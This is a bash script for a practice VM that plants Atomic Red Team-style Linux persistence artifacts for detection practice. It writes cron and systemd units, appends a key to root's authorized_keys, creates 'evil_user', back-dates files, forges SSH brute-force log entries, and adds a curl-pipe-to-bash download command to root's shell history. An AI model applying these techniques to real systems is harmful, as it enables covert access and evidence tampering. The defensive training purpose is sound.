#!/bin/bash
# =============================================================================
# PRACTICE ONLY.  Plants harmless "persistence tricks" modelled on Atomic Red Team
# Linux tests, so you have something to find with your tool.  Every trick only
# writes a text line into /tmp - nothing malicious runs.
#
#   sudo ./plant_tricks.sh --yes-this-is-a-practice-vm             # plant all
#   sudo ./plant_tricks.sh --yes-this-is-a-practice-vm --only cron-user,new-user
#   sudo ./cleanup_tricks.sh --yes-this-is-a-practice-vm            # remove them
#
# Tricks (MITRE id):
#   cron-user        T1053.003  line in root's crontab -> /tmp/art-evil.sh
#   cron-daily       T1053.003  script dropped in /etc/cron.daily
#   systemd-timer    T1053.006  art-timer.service + art-timer.timer
#   systemd-service  T1543.002  art-systemd-service.service
#   systemd-transient T1053.006 transient timer via systemd-run (Atomic test 3), lives only in /run
#   ssh-key          T1098.004  extra key appended to /root/.ssh/authorized_keys
#   new-user         T1136.001  system account evil_user with a bash shell
#   bashrc           T1546.004  line appended to /root/.bashrc
#   timestomp        T1070.006  fake timestamps (touch -t / touch -r)
#   auth-log         T1110.001  simulated SSH brute-force + sudo escalation log entries
#   proc-net         T1571      harmless /tmp binary + localhost:31337 listener
#   shell-history    T1059.004  risky command lines appended to /root/.bash_history
# =============================================================================
set -u
[ "${1:-}" = "--yes-this-is-a-practice-vm" ] || { sed -n '2,20p' "$0"; exit 1; }
shift
[ "$(id -u)" = 0 ] || { echo "run as root (sudo)"; exit 1; }
ONLY=""
[ "${1:-}" = "--only" ] && ONLY=",${2:-},"
want() { [ -z "$ONLY" ] || case "$ONLY" in *",$1,"*) return 0;; *) return 1;; esac; }
have() { command -v "$1" >/dev/null 2>&1; }
say() { echo "[plant] $*"; }

KEY='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGNlGL7RvKyziEMaBB/YUGYcfncyZE0FODZJDGxcmtpK atomic-red-team-test'

if want cron-user; then
  printf '#!/bin/bash\necho "Hello from Atomic Red Team T1053.003" > /tmp/art-cron.log\n' > /tmp/art-evil.sh
  chmod +x /tmp/art-evil.sh
  if have crontab; then ( crontab -l 2>/dev/null; echo '* * * * * /tmp/art-evil.sh' ) | crontab -
  else mkdir -p /var/spool/cron/crontabs; echo '* * * * * /tmp/art-evil.sh' >> /var/spool/cron/crontabs/root; fi
  say "cron-user: root crontab"
fi
if want cron-daily; then
  printf '#!/bin/bash\necho "Hello from Atomic Red Team T1053.003 daily" > /tmp/art-cron-daily.log\n' > /etc/cron.daily/art-cron-script
  chmod +x /etc/cron.daily/art-cron-script; say "cron-daily: /etc/cron.daily/art-cron-script"
fi
if want systemd-timer; then
  cat > /etc/systemd/system/art-timer.service <<'U'
[Unit]
Description=Atomic Red Team timer test service
[Service]
Type=oneshot
ExecStart=/bin/touch /tmp/art-timer-ran
U
  cat > /etc/systemd/system/art-timer.timer <<'U'
[Unit]
Description=Atomic Red Team timer test
[Timer]
OnBootSec=2min
OnUnitActiveSec=5min
Unit=art-timer.service
[Install]
WantedBy=timers.target
U
  mkdir -p /etc/systemd/system/timers.target.wants
  ln -sf /etc/systemd/system/art-timer.timer /etc/systemd/system/timers.target.wants/art-timer.timer
  [ -d /run/systemd/system ] && { systemctl daemon-reload; systemctl start art-timer.timer; }
  say "systemd-timer: art-timer.timer"
fi
if want systemd-service; then
  cat > /etc/systemd/system/art-systemd-service.service <<'U'
[Unit]
Description=Atomic Red Team systemd service test
[Service]
Type=oneshot
RemainAfterExit=yes
ExecStart=/bin/bash -c "echo 'Hello from Atomic Red Team T1543.002' > /tmp/art-service.log"
[Install]
WantedBy=multi-user.target
U
  mkdir -p /etc/systemd/system/multi-user.target.wants
  ln -sf /etc/systemd/system/art-systemd-service.service /etc/systemd/system/multi-user.target.wants/art-systemd-service.service
  [ -d /run/systemd/system ] && { systemctl daemon-reload; systemctl start art-systemd-service.service; }
  say "systemd-service: art-systemd-service.service"
fi
if want systemd-transient; then
  if [ -d /run/systemd/system ] && have systemd-run; then
    systemd-run --unit=art-transient --on-calendar '*:0/1' /bin/sh -c 'echo "$(date) $(whoami)" >> /tmp/art-transient.log' >/dev/null 2>&1
    say "systemd-transient: art-transient.timer (systemd-run)"
  else                                # no running systemd (container): write what systemd-run would write
    mkdir -p /run/systemd/transient
    printf '# This is a transient unit file, created programmatically via the systemd API. Do not edit.\n[Unit]\nDescription=/bin/sh -c echo art\n\n[Timer]\nOnCalendar=*:0/1\nRemainAfterElapse=no\n' > /run/systemd/transient/art-transient.timer
    printf '# This is a transient unit file, created programmatically via the systemd API. Do not edit.\n[Unit]\nDescription=/bin/sh -c echo art\n\n[Service]\nExecStart=\nExecStart="/bin/sh" "-c" "echo \\"$(date) $(whoami)\\" >> /tmp/art-transient.log"\n' > /run/systemd/transient/art-transient.service
    say "systemd-transient: simulated files in /run/systemd/transient (no running systemd)"
  fi
fi
if want ssh-key; then
  mkdir -p /root/.ssh && chmod 700 /root/.ssh
  echo "$KEY" >> /root/.ssh/authorized_keys && chmod 600 /root/.ssh/authorized_keys
  say "ssh-key: appended to /root/.ssh/authorized_keys"
fi
if want new-user; then
  if have useradd; then useradd -M -N -r -s /bin/bash -c evil_account evil_user && say "new-user: evil_user"
  else say "new-user: useradd not found, skipped"; fi
fi
if want bashrc; then
  echo 'echo "Hello from Atomic Red Team T1546.004" > /tmp/art-bashrc.log' >> /root/.bashrc
  say "bashrc: appended to /root/.bashrc"
fi
if want timestomp; then
  echo "t" > /tmp/art-T1070.006-mod.txt;    touch -m -t 197001010000.00 /tmp/art-T1070.006-mod.txt
  echo "t" > /tmp/art-T1070.006-access.txt; touch -a -t 197001010000.00 /tmp/art-T1070.006-access.txt
  echo "t" > /tmp/art-T1070.006-ref.txt;    touch -acmr /bin/sh /tmp/art-T1070.006-ref.txt
  [ -f /tmp/art-evil.sh ] && touch -r /bin/ls /tmp/art-evil.sh       # make the dropped script look old
  say "timestomp: /tmp/art-T1070.006-*.txt (and art-evil.sh back-dated)"
fi
if want auth-log; then
  NOW_ISO=$(date -u +%Y-%m-%dT%H:%M:%S+00:00)
  HOST_N=$(hostname 2>/dev/null || echo localhost)
  if [ -S /dev/log ] && have logger; then
    for p in 55501 55502 55503 55504 55505; do
      logger -p authpriv.info -t "sshd[99991]" "Failed password for invalid user art_attacker from 198.51.100.250 port $p ssh2"
    done
    logger -p authpriv.info -t "sshd[99992]" "Accepted password for root from 198.51.100.250 port 55506 ssh2"
    logger -p authpriv.info -t "sudo" "art_attacker : TTY=pts/9 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i"
    sleep 1
    say "auth-log: sent brute-force + sudo test events via logger"
  else
    mkdir -p /var/log
    {
      for p in 55501 55502 55503 55504 55505; do
        echo "$NOW_ISO $HOST_N sshd[99991]: Failed password for invalid user art_attacker from 198.51.100.250 port $p ssh2"
      done
      echo "$NOW_ISO $HOST_N sshd[99992]: Accepted password for root from 198.51.100.250 port 55506 ssh2"
      echo "$NOW_ISO $HOST_N sudo: art_attacker : TTY=pts/9 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i"
    } >> /var/log/auth.log
    say "auth-log: appended brute-force + sudo test entries to /var/log/auth.log"
  fi
fi
if want proc-net; then
  SLEEP_BIN=$(command -v sleep || true)
  if [ -n "$SLEEP_BIN" ]; then
    cp "$SLEEP_BIN" /tmp/art-c2-beacon && chmod +x /tmp/art-c2-beacon
    /tmp/art-c2-beacon 120 >/dev/null 2>&1 &
    echo $! > /tmp/art-c2.pid
  fi
  if have python3; then
    cat > /tmp/art-listener.py <<'PY'
import socket, time
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", 31337))
s.listen(1)
time.sleep(120)
PY
    python3 /tmp/art-listener.py >/dev/null 2>&1 &
    echo $! > /tmp/art-listener.pid
    sleep 0.3
  fi
  say "proc-net: started /tmp/art-c2-beacon and 127.0.0.1:31337 listener"
fi
if want shell-history; then
  {
    echo 'curl -s http://198.51.100.250/art-payload.sh | bash # art-history-trick'
    echo 'chmod +s /tmp/art-evil.sh # art-history-trick'
    echo 'rm -f /var/log/art-dummy.log # art-history-trick'
  } >> /root/.bash_history
  say "shell-history: appended risky command examples to /root/.bash_history"
fi
say "done. Now run the collector."
